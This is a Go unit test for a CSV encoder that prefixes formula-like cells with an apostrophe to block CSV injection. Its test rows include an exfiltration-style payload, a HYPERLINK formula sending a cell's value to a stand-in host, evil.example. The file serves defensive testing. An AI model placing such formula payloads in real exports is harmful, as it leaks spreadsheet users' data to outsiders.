package rt

// csv_safe_test.go — Std.Csv.encodeSafe (v0.33.0, P12): a cell a spreadsheet
// would run as a formula is written as text (OWASP, CSV injection).

import (
	"encoding/csv"
	"strings"
	"testing"
)

func TestCsvEncodeSafeGuardsFormulaCells(t *testing.T) {
	doc := map[string]any{
		"header": []any{"name", "=note"},
		"rows": []any{
			[]any{"=HYPERLINK(\"http://evil.example/?\"&A1,\"click\")", "plain"},
			[]any{"+1+1", "-2+3"},
			[]any{"@SUM(A1:A2)", "\tlead tab"},
			[]any{"\r=1", "a=b"},
			[]any{"", "ok"},
		},
	}
	out := Csv_encodeSafe(doc).(string)
	recs, err := csv.NewReader(strings.NewReader(out)).ReadAll()
	if err != nil {
		t.Fatalf("encodeSafe wrote CSV that does not read back: %v\n%s", err, out)
	}
	want := [][]string{
		{"name", "'=note"},
		{"'=HYPERLINK(\"http://evil.example/?\"&A1,\"click\")", "plain"},
		{"'+1+1", "'-2+3"},
		{"'@SUM(A1:A2)", "'\tlead tab"},
		{"'\r=1", "a=b"},
		{"", "ok"},
	}
	if len(recs) != len(want) {
		t.Fatalf("got %d records, want %d:\n%s", len(recs), len(want), out)
	}
	for i := range want {
		for j := range want[i] {
			// encoding/csv reads a \r inside a quoted field as written.
			if recs[i][j] != want[i][j] {
				t.Errorf("cell [%d][%d] = %q, want %q", i, j, recs[i][j], want[i][j])
			}
		}
	}
	// encode is unchanged: it writes the cell as given.
	if plain := Csv_encode(doc).(string); !strings.Contains(plain, "=HYPERLINK") || strings.Contains(plain, "'=HYPERLINK") {
		t.Fatalf("encode changed: %s", plain)
	}
}
